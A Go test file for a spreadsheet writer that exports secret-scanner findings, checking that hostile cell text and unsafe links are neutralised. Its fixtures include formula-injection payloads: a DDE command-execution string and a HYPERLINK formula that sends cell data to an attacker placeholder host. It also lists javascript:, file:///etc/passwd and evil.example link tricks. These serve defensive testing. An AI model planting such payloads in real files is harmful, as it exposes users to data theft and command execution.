package xlsx

import (
	"archive/zip"
	"bytes"
	"encoding/xml"
	"errors"
	"io"
	"math"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

// hostile holds cell text an attacker controls through a scanned repo.
var hostile = []string{
	"=1+1",
	"+SUM(1,2)",
	"-2+3",
	"+1",
	"-1",
	"@SUM(1)",
	"=HYPERLINK(\"http://attacker.invalid/?\"&A1,\"click\")",
	"-----BEGIN RSA PRIVATE KEY-----",
	"=cmd|' /C calc'!A0",
	"\t=cmd|' /C calc'!A0",
	"\n=1+1",
	"\r=1+1",
	" =1+1",
	"＝1+1",
	"\tleading tab",
	"ctl\x00\x01\x1fchars\x7f and ￾ noncharacter",
	"bad utf8 \xff\xfe end",
	"surrogate \xed\xa0\x80 half",
	"multi\nline\r\ntext",
	"  spaces  ",
	"emoji \U0001F511 key",
	"<xml> & \"quotes\" 'apos' ]]>",
}

// sample builds a workbook shaped like the report, with hostile cells.
func sample() *Workbook {
	long := strings.Repeat("0123456789", 4000) // 40000 chars
	var w Workbook
	p := w.Add("People", "name", "title", "role_class", "tier", "points", "emails", "accounts", "evidence")
	p.Row(T("Jane Example"), T("Platform Engineer"), T("devops"), T("confirmed"), N(11), T("jane@example.com"), T("github:jexample"), T("org_member(+5)"))
	a := w.Add("Accounts", "platform", "account", "url", "tier", "points")
	a.Row(T("github"), T("jexample"), L("https://github.com/jexample", "https://github.com/jexample"), T("confirmed"), N(9))
	r := w.Add("Repositories", "platform", "repo", "url", "size_kb")
	r.Row(T("npm"), T("demo-widget"), L("", "https://www.npmjs.com/package/demo-widget"), I(12))
	s := w.Add("Secrets", "secret_id", "tier", "score", "reasons", "secret_hash", "redacted", "rule", "scanner", "scope", "repo", "file", "line", "commit",
		"author", "email", "company_author", "date", "on_branch", "in_head", "url", "context")
	for i, h := range hostile {
		s.Row(N(float64(i+1)), T("high"), N(9), T("specific detector"), T("ab12"), T(h), T("Github"), T("gitleaks"), T("employee"),
			T("npm:demo-widget"), T(h), N(3), T("0123456789abcdef0123456789abcdef01234567"), T("jane"), T("jane@example.com"), T("true"), T("2024-03-01"),
			T("yes"), T("yes"), L("lib/config.js", "https://unpkg.com/demo-widget@1.0.0/lib/config.js"), T("findings/x.txt"))
	}
	s.Row(N(99), T("low"), N(0), T(long), T("ff"), T("****"), T("generic-api-key"), T("gitleaks"), T("company"), T("github:x/y"), T("a.txt"), N(1), T(""),
		T(""), T(""), T("false"), T(""), T("?"), T("?"), L("bad", "javascript:alert(1)"), T(""))
	c := w.Add("Coverage", "collector", "done", "error", "gap_reason")
	c.Row(T("npm_packages"), N(3), N(0), T("versions capped at 10 of 57"))
	w.Add("Bad/Name:[x]*?", "a").Row(T("sheet name cleaned"))
	return &w
}

func build(t testing.TB, w *Workbook) []byte {
	t.Helper()
	var buf bytes.Buffer
	if err := w.Write(&buf); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

// parts unzips a workbook and checks that every part is well-formed XML.
func parts(t testing.TB, b []byte) map[string][]byte {
	t.Helper()
	zr, err := zip.NewReader(bytes.NewReader(b), int64(len(b)))
	if err != nil {
		t.Fatal(err)
	}
	files := map[string][]byte{}
	for _, f := range zr.File {
		rc, err := f.Open()
		if err != nil {
			t.Fatal(err)
		}
		data, err := io.ReadAll(rc)
		rc.Close()
		if err != nil {
			t.Fatal(err)
		}
		if err := wellFormed(data); err != nil {
			t.Fatalf("%s: %v", f.Name, err)
		}
		files[f.Name] = data
	}
	return files
}

func wellFormed(b []byte) error {
	d := xml.NewDecoder(bytes.NewReader(b))
	for {
		if _, err := d.Token(); err == io.EOF {
			return nil
		} else if err != nil {
			return err
		}
	}
}

type xCell struct {
	R  string    `xml:"r,attr"`
	T  string    `xml:"t,attr"`
	S  string    `xml:"s,attr"`
	F  *struct{} `xml:"f"`
	V  string    `xml:"v"`
	Is struct {
		T string `xml:"t"`
	} `xml:"is"`
}

type xSheet struct {
	Rows []struct {
		R     string  `xml:"r,attr"`
		Cells []xCell `xml:"c"`
	} `xml:"sheetData>row"`
	Pane *struct {
		YSplit string `xml:"ySplit,attr"`
		State  string `xml:"state,attr"`
	} `xml:"sheetViews>sheetView>pane"`
	Filter *struct {
		Ref string `xml:"ref,attr"`
	} `xml:"autoFilter"`
	Cols []struct {
		Width string `xml:"width,attr"`
	} `xml:"cols>col"`
	Links []struct {
		Ref string `xml:"ref,attr"`
		ID  string `xml:"http://schemas.openxmlformats.org/officeDocument/2006/relationships id,attr"`
	} `xml:"hyperlinks>hyperlink"`
}

type xRels struct {
	Rels []struct {
		ID     string `xml:"Id,attr"`
		Target string `xml:"Target,attr"`
		Mode   string `xml:"TargetMode,attr"`
	} `xml:"Relationship"`
}

func sheetOf(t testing.TB, files map[string][]byte, n string) xSheet {
	t.Helper()
	var sh xSheet
	if err := xml.Unmarshal(files["xl/worksheets/sheet"+n+".xml"], &sh); err != nil {
		t.Fatal(err)
	}
	return sh
}

// cellAt finds a cell by reference: empty cells are not written, so
// positions in a row do not match columns.
func cellAt(sh xSheet, ref string) xCell {
	for _, r := range sh.Rows {
		for _, c := range r.Cells {
			if c.R == ref {
				return c
			}
		}
	}
	return xCell{}
}

func utf16Len(s string) int { return len(utf16.Encode([]rune(s))) }

func TestReadBack(t *testing.T) {
	b := build(t, sample())
	if !bytes.Equal(b, build(t, sample())) {
		t.Fatal("output is not deterministic")
	}
	files := parts(t, b)
	if bytes.Contains(b, []byte("<f>")) {
		t.Fatal("formula element in output")
	}
	if !bytes.Contains(files["xl/workbook.xml"], []byte(`name="Bad_Name__x___"`)) {
		t.Errorf("sheet name not cleaned: %s", files["xl/workbook.xml"])
	}
	sh := sheetOf(t, files, "4")
	last := len(hostile) + 2
	if sh.Pane == nil || sh.Pane.YSplit != "1" || sh.Pane.State != "frozen" {
		t.Errorf("pane: %+v", sh.Pane)
	}
	if sh.Filter == nil || sh.Filter.Ref != "A1:U"+itoa(last) || len(sh.Cols) != 21 {
		t.Errorf("filter %+v, %d cols", sh.Filter, len(sh.Cols))
	}
	if !bytes.Contains(files["xl/workbook.xml"], []byte(`localSheetId="3" hidden="1">&apos;Secrets&apos;!$A$1:$U$`+itoa(last)+`<`)) {
		t.Errorf("filter name: %s", files["xl/workbook.xml"])
	}
	for _, row := range sh.Rows {
		for _, c := range row.Cells {
			if c.F != nil {
				t.Fatalf("%s has a formula", c.R)
			}
			if c.T != "inlineStr" && c.T != "" {
				t.Fatalf("%s has type %q", c.R, c.T)
			}
		}
	}
	for i, h := range hostile {
		c := sh.Rows[i+1].Cells[5]
		want, _ := Clean(h)
		if c.Is.T != want {
			t.Errorf("row %d: read back %q, want %q", i+2, c.Is.T, want)
		}
		if formulaLike(want) != (c.S == "2") {
			t.Errorf("row %d: quotePrefix style %q for %q", i+2, c.S, want)
		}
	}
	long := sh.Rows[len(sh.Rows)-1].Cells[3].Is.T
	if utf16Len(long) != MaxCellChars || !strings.HasSuffix(long, TruncMarker) {
		t.Errorf("long cell: %d units", utf16Len(long))
	}
	var rels xRels
	if err := xml.Unmarshal(files["xl/worksheets/_rels/sheet4.xml.rels"], &rels); err != nil {
		t.Fatal(err)
	}
	if len(rels.Rels) != len(hostile) || len(sh.Links) != len(hostile) {
		t.Errorf("%d relationships, %d hyperlinks, want %d", len(rels.Rels), len(sh.Links), len(hostile))
	}
	for _, r := range rels.Rels {
		if r.Mode != "External" || !strings.HasPrefix(r.Target, "https://") {
			t.Errorf("relationship %+v", r)
		}
	}
	// The refused javascript: link keeps its text without link style.
	if c := cellAt(sh, "T"+itoa(last)); c.Is.T != "bad" || c.S != "" {
		t.Errorf("javascript: cell %+v", c)
	}
	// An empty link text shows the address.
	repo := sheetOf(t, files, "3")
	if c := repo.Rows[1].Cells[2]; c.Is.T != "https://www.npmjs.com/package/demo-widget" || c.S != "3" {
		t.Errorf("link cell %+v", c)
	}
	if c := repo.Rows[1].Cells[3]; c.T != "" || c.V != "12" {
		t.Errorf("number cell %+v", c)
	}
}

var itoa = strconv.Itoa

func TestClean(t *testing.T) {
	exact := strings.Repeat("a", MaxCellChars)
	tests := []struct {
		in, want string
		cut      bool
	}{
		{"plain", "plain", false},
		{"a\x00b\x0bc\x1f", "abc", false},
		{"tab\tlf\ncr\r", "tab\tlf\ncr\r", false},
		{"￾￿", "", false},
		{"bad \xff", "bad �", false},
		{"half \xed\xa0\x80", "half �", false},
		{exact, exact, false},
		{exact + "\x00", exact, false},
		{exact + "b", strings.Repeat("a", MaxCellChars-len(TruncMarker)) + TruncMarker, true},
	}
	for _, tc := range tests {
		got, cut := Clean(tc.in)
		if got != tc.want || cut != tc.cut {
			t.Errorf("Clean(%.20q) = %.20q (len %d), %v; want %.20q, %v", tc.in, got, len(got), cut, tc.want, tc.cut)
		}
	}
	// A surrogate pair straddling the cut is dropped whole.
	pairs := strings.Repeat("a", MaxCellChars-len(TruncMarker)-1) + strings.Repeat("\U0001F511", 10)
	got, cut := Clean(pairs)
	if !cut || utf16Len(got) != MaxCellChars-1 || !strings.HasSuffix(got, "a"+TruncMarker) {
		t.Errorf("surrogate cut: %d units, cut %v", utf16Len(got), cut)
	}
	// Excel counts UTF-16 units, so 20,000 emoji (40,000 units) are cut.
	got, cut = Clean(strings.Repeat("\U0001F511", 20000))
	if !cut || utf16Len(got) > MaxCellChars {
		t.Errorf("emoji cut: %d units, cut %v", utf16Len(got), cut)
	}
}

func TestFormulaLike(t *testing.T) {
	yes := []string{"=1", "+1", "-1", "@SUM(1)", "\t=1", "\r=1", "\n=1", "  =1", "\tx", "＝1", "＠1"}
	no := []string{"", "a=1", "1", " ", "x-1", "'=1"}
	for _, s := range yes {
		if !formulaLike(s) {
			t.Errorf("formulaLike(%q) = false", s)
		}
	}
	for _, s := range no {
		if formulaLike(s) {
			t.Errorf("formulaLike(%q) = true", s)
		}
	}
}

func TestSheetName(t *testing.T) {
	used := map[string]bool{"history": true}
	long := strings.Repeat("x", 40)
	tests := []struct{ in, want string }{
		{"People", "People"},
		{"people", "people (2)"},
		{"PEOPLE", "PEOPLE (3)"},
		{"a[b]c:d*e?f/g\\h", "a_b_c_d_e_f_g_h"},
		{"", "Sheet"},
		{"'''", "Sheet (2)"},
		{"'quoted'", "quoted"},
		{"History", "History (2)"},
		{long, strings.Repeat("x", 31)},
		{long, strings.Repeat("x", 27) + " (2)"},
		{"line\nbreak\x00", "line break"},
		{strings.Repeat("y", 30) + "'z", strings.Repeat("y", 30)},
		{strings.Repeat("e", 30) + "\U0001F511", strings.Repeat("e", 30)},
	}
	for _, tc := range tests {
		if got := sheetName(tc.in, used); got != tc.want {
			t.Errorf("sheetName(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
	for n := range used {
		if utf16Len(n) > maxSheetName || strings.ContainsAny(n, `[]:*?/\`) {
			t.Errorf("bad name %q", n)
		}
	}
}

func TestLinkTarget(t *testing.T) {
	ok := map[string]string{
		"https://github.com/o/r":               "https://github.com/o/r",
		"http://example.com/a?b=c&d=e#L10-L20": "http://example.com/a?b=c&d=e#L10-L20",
		"HTTPS://example.com/x":                "https://example.com/x",
		"https://example.com/café":             "https://example.com/caf%C3%A9",
		"https://example.com:8443/p%20q":       "https://example.com:8443/p%20q",
		"https://example.com/a\"b<c>'d":        "https://example.com/a%22b%3Cc%3E%27d",
		// Go passes the query through raw. A relationship target must be a
		// valid URI, so the bytes RFC 3986 forbids and a stray % are encoded.
		"https://example.com/p?q=\"<>^`{|}":    "https://example.com/p?q=%22%3C%3E%5E%60%7B%7C%7D",
		"https://example.com/p?q=café&r=%zz%4": "https://example.com/p?q=caf%C3%A9&r=%25zz%254",
		"https://example.com/p?q=%41%2f":       "https://example.com/p?q=%41%2f",
	}
	for in, want := range ok {
		got, valid := linkTarget(in)
		if !valid || got != want {
			t.Errorf("linkTarget(%q) = %q, %v; want %q", in, got, valid, want)
		}
	}
	refused := []string{
		"", "javascript:alert(1)", "JavaScript://example.com/%0Aalert(1)", "file:///etc/passwd", `\\host\share`,
		"https://example.com/a\nb", "https://example.com/a\rb", "https://example.com/\tx", "https://example.com/a b",
		"https://user:pass@example.com/", "https://tok@example.com/", "data:text/html,x", "mailto:a@example.com",
		"ftp://example.com/", "//example.com/x", "https:///x", "https:x", "https://example.com\\@evil.example/",
		"https://exämple.com/", "https://example.com/" + strings.Repeat("a", maxURL), "https://example.com/\x00",
		"https://example.com/\xff", "/relative/path", "lib/config.js",
	}
	for _, in := range refused {
		if got, valid := linkTarget(in); valid {
			t.Errorf("linkTarget(%q) = %q, want refused", in, got)
		}
	}
}

func TestNumbers(t *testing.T) {
	var w Workbook
	w.Add("n").Row(N(1.5), N(-0.25), N(1e21), N(math.NaN()), N(math.Inf(-1)), I(1<<60), I(-7))
	sh := sheetOf(t, parts(t, build(t, &w)), "1")
	c := sh.Rows[0].Cells
	want := []struct{ t, v string }{
		{"", "1.5"}, {"", "-0.25"}, {"", "1e+21"}, {"inlineStr", "NaN"}, {"inlineStr", "-Inf"},
		{"inlineStr", "1152921504606846976"}, {"", "-7"},
	}
	for i, w := range want {
		got := c[i].V
		if c[i].T == "inlineStr" {
			got = c[i].Is.T
		}
		if c[i].T != w.t || got != w.v {
			t.Errorf("cell %d: %+v, want %+v", i, c[i], w)
		}
	}
	if c[4].S != "2" {
		t.Errorf("-Inf text without quotePrefix: %+v", c[4])
	}
}

func TestEmptyShapes(t *testing.T) {
	// No sheet at all still makes a valid workbook.
	files := parts(t, build(t, &Workbook{}))
	if !bytes.Contains(files["xl/workbook.xml"], []byte(`<sheet name="Sheet" sheetId="1"`)) {
		t.Errorf("empty workbook: %s", files["xl/workbook.xml"])
	}

	var w Workbook
	w.Add("header only", "a", "b", "c")
	w.Add("no columns")
	w.Add("empty rows").Row()
	files = parts(t, build(t, &w))
	sh := sheetOf(t, files, "1")
	if sh.Filter == nil || sh.Filter.Ref != "A1:C1" || len(sh.Rows) != 1 || len(sh.Cols) != 3 || sh.Pane == nil {
		t.Errorf("header only: %+v", sh)
	}
	sh = sheetOf(t, files, "2")
	if sh.Filter != nil || len(sh.Rows) != 0 || len(sh.Cols) != 0 || sh.Pane != nil {
		t.Errorf("no columns: %+v", sh)
	}
	sh = sheetOf(t, files, "3")
	if len(sh.Rows) != 1 || sh.Rows[0].R != "1" || len(sh.Rows[0].Cells) != 0 {
		t.Errorf("empty row: %+v", sh)
	}
	if !bytes.Contains(files["xl/workbook.xml"], []byte(`$A$1:$C$1<`)) || bytes.Count(files["xl/workbook.xml"], []byte("_FilterDatabase")) != 1 {
		t.Errorf("defined names: %s", files["xl/workbook.xml"])
	}
}

func TestWidths(t *testing.T) {
	var w Workbook
	s := w.Add("w", "short", "a header that is fairly long", "fixed")
	s.Widths = []float64{0, 0, 12, 400}
	s.Row(T(strings.Repeat("z", 100)), T("x"), T("y"))
	sh := sheetOf(t, parts(t, build(t, &w)), "1")
	got := []string{}
	for _, c := range sh.Cols {
		got = append(got, c.Width)
	}
	if strings.Join(got, ",") != "60.0,32.0,12.0,255.0" {
		t.Errorf("widths %v", got)
	}

	// A long number widens its column, or Excel would show it as 1.23E+11.
	w = Workbook{}
	w.Add("num").Row(N(123456789012), I(7))
	sh = sheetOf(t, parts(t, build(t, &w)), "1")
	if len(sh.Cols) != 2 || sh.Cols[0].Width != "14.0" || sh.Cols[1].Width != "8.0" {
		t.Errorf("number widths %+v", sh.Cols)
	}

	// More widths than Excel has columns, and a width too small to show.
	w = Workbook{}
	s = w.Add("many", "a")
	s.Widths = make([]float64, MaxCols+100)
	s.Widths[0] = 1e-9
	sh = sheetOf(t, parts(t, build(t, &w)), "1")
	if len(sh.Cols) != MaxCols || sh.Cols[0].Width != "1.0" {
		t.Errorf("%d cols, first width %v", len(sh.Cols), sh.Cols[0].Width)
	}
}

// TestStreamingEqualsWorkbook: the two APIs write the same bytes.
func TestStreamingEqualsWorkbook(t *testing.T) {
	want := build(t, sample())
	var buf bytes.Buffer
	xw := NewWriter(&buf)
	for _, s := range sample().Sheets {
		sw, err := xw.NewSheet(s.Name, s.Header, s.Widths)
		if err != nil {
			t.Fatal(err)
		}
		row := make([]Cell, 0, 32)
		for _, r := range s.Rows {
			// Reuse the slice: the writer must copy what it keeps.
			row = append(row[:0], r...)
			if err := sw.Row(row...); err != nil {
				t.Fatal(err)
			}
			for i := range row {
				row[i] = T("overwritten")
			}
		}
	}
	if err := xw.Close(); err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(buf.Bytes(), want) {
		t.Fatal("streaming and in-memory output differ")
	}
}

// TestSheetRowCopies: Sheet.Row keeps its own copy, like SheetWriter.Row.
func TestSheetRowCopies(t *testing.T) {
	var w Workbook
	s := w.Add("s", "a")
	row := []Cell{T("first")}
	s.Row(row...)
	row[0] = T("second")
	s.Row(row...)
	sh := sheetOf(t, parts(t, build(t, &w)), "1")
	if a2, a3 := cellAt(sh, "A2").Is.T, cellAt(sh, "A3").Is.T; a2 != "first" || a3 != "second" {
		t.Errorf("rows read back %q, %q", a2, a3)
	}
}

// countWriter counts bytes, so a large sheet need not be kept.
type countWriter struct{ n int64 }

func (c *countWriter) Write(p []byte) (int, error) { c.n += int64(len(p)); return len(p), nil }

func TestHundredThousandRows(t *testing.T) {
	const rows = 100000
	var buf bytes.Buffer
	xw := NewWriter(&buf)
	sw, err := xw.NewSheet("big", []string{"id", "repo", "url", "note"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < rows; i++ {
		u := "https://github.com/example/repo" + itoa(i)
		// No link text: past the limit the cell must still show the address.
		if err := sw.Row(I(int64(i)), T("example/repo"+itoa(i)), L("", u), T("=1+1")); err != nil {
			t.Fatal(err)
		}
	}
	if err := xw.Close(); err != nil {
		t.Fatal(err)
	}
	files := parts(t, buf.Bytes())
	sh := sheetOf(t, files, "1")
	if len(sh.Rows) != rows+1 || len(sh.Links) != MaxLinks {
		t.Fatalf("%d rows, %d links", len(sh.Rows), len(sh.Links))
	}
	// Past the hyperlink limit the address stays as plain text.
	after := sh.Rows[MaxLinks+1].Cells[2]
	if after.R != "C"+itoa(MaxLinks+2) || after.S != "" || after.Is.T != "https://github.com/example/repo"+itoa(MaxLinks) {
		t.Errorf("cell after the link limit: %+v", after)
	}
	if !bytes.Contains(files["xl/workbook.xml"], []byte("$A$1:$D$100001<")) {
		t.Errorf("filter range: %s", files["xl/workbook.xml"])
	}
}

// TestStreamingMemory: rows are not held, so the heap stays small while a
// 100,000-row sheet is written.
func TestStreamingMemory(t *testing.T) {
	const rows = 100000
	cw := &countWriter{}
	xw := NewWriter(cw)
	sw, err := xw.NewSheet("big", []string{"id", "repo", "note", "context"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	start := time.Now()
	var peak uint64
	note := strings.Repeat("n", 200)
	for i := 0; i < rows; i++ {
		if err := sw.Row(I(int64(i)), T("example/repo"+itoa(i)), T(note), T("findings/"+itoa(i)+".txt")); err != nil {
			t.Fatal(err)
		}
		if i%25000 == 24999 {
			runtime.GC()
			var ms runtime.MemStats
			runtime.ReadMemStats(&ms)
			peak = max(peak, ms.HeapAlloc)
		}
	}
	if err := xw.Close(); err != nil {
		t.Fatal(err)
	}
	t.Logf("%d rows in %v, %d bytes written, live heap at most %d KB", rows, time.Since(start), cw.n, peak>>10)
	// The rows alone are about 25 MB of text. The writer keeps none of them.
	if peak > 16<<20 {
		t.Errorf("live heap %d KB while streaming", peak>>10)
	}
}

func TestErrors(t *testing.T) {
	xw := NewWriter(io.Discard)
	if _, err := xw.NewSheet("wide", make([]string, MaxCols+1), nil); !errors.Is(err, ErrTooManyCols) {
		t.Errorf("wide header: %v", err)
	}
	a, _ := xw.NewSheet("a", nil, nil)
	if err := a.Row(make([]Cell, MaxCols+1)...); !errors.Is(err, ErrTooManyCols) {
		t.Errorf("wide row: %v", err)
	}
	if _, err := xw.NewSheet("b", nil, nil); err != nil {
		t.Fatal(err)
	}
	if err := a.Row(T("late")); !errors.Is(err, ErrClosed) {
		t.Errorf("row on a finished sheet: %v", err)
	}
	if err := xw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := xw.Close(); !errors.Is(err, ErrClosed) {
		t.Errorf("second close: %v", err)
	}
	if _, err := xw.NewSheet("c", nil, nil); !errors.Is(err, ErrClosed) {
		t.Errorf("sheet after close: %v", err)
	}

	// A failing destination surfaces and stays failed.
	fw := NewWriter(failWriter{})
	s, _ := fw.NewSheet("x", []string{"a"}, nil)
	var werr error
	for i := 0; i < 5000 && werr == nil; i++ {
		werr = s.Row(T(strings.Repeat("q", 100) + itoa(i)))
	}
	if cerr := fw.Close(); werr == nil && cerr == nil {
		t.Error("write error not reported")
	}
	if err := fw.Close(); err == nil {
		t.Error("error not sticky")
	}
}

type failWriter struct{}

func (failWriter) Write([]byte) (int, error) { return 0, errors.New("disk full") }

func TestRowLimit(t *testing.T) {
	if testing.Short() {
		t.Skip("writes a million rows")
	}
	for _, header := range [][]string{{"a"}, nil} {
		xw := NewWriter(&countWriter{})
		s, _ := xw.NewSheet("full", header, nil)
		for i := len(header); i < MaxRows; i++ {
			if err := s.Row(); err != nil {
				t.Fatalf("row %d: %v", i, err)
			}
		}
		if err := s.Row(); !errors.Is(err, ErrTooManyRows) {
			t.Fatalf("row past the limit: %v", err)
		}
		if err := xw.Close(); err != nil {
			t.Fatal(err)
		}
	}
}

// TestRefusedLinkText: a refused link with no text of its own is shown as
// plain text, never as a hyperlink, and never with its user information.
func TestRefusedLinkText(t *testing.T) {
	cases := []struct{ link, want string }{
		{"javascript:alert(1)", "javascript:alert(1)"},
		{`\\host\share`, `\\host\share`},
		{"file:///etc/passwd", "file:///etc/passwd"},
		{"https://user:s3cr3t@example.com/x", "https://example.com/x"},
		{"//tok@example.com/x", "//example.com/x"},
		{"https://user:s3cr3t@example.com/a b\n", ""},
		{"https:user:s3cr3t@example.com", ""},
		{"https://example.com/a\nb", "https://example.com/a\nb"},
	}
	var w Workbook
	s := w.Add("links", "url")
	for _, c := range cases {
		s.Row(L("", c.link))
	}
	files := parts(t, build(t, &w))
	if _, has := files["xl/worksheets/_rels/sheet1.xml.rels"]; has {
		t.Error("a refused link became a relationship")
	}
	sh := sheetOf(t, files, "1")
	if len(sh.Links) != 0 {
		t.Errorf("hyperlinks %+v", sh.Links)
	}
	for i, c := range cases {
		got := cellAt(sh, "A"+itoa(i+2))
		if got.Is.T != c.want || got.S != "" {
			t.Errorf("L(\"\", %q) shown as %+v, want %q", c.link, got, c.want)
		}
	}
	if bytes.Contains(files["xl/worksheets/sheet1.xml"], []byte("s3cr3t")) {
		t.Error("user information written to the workbook")
	}
}
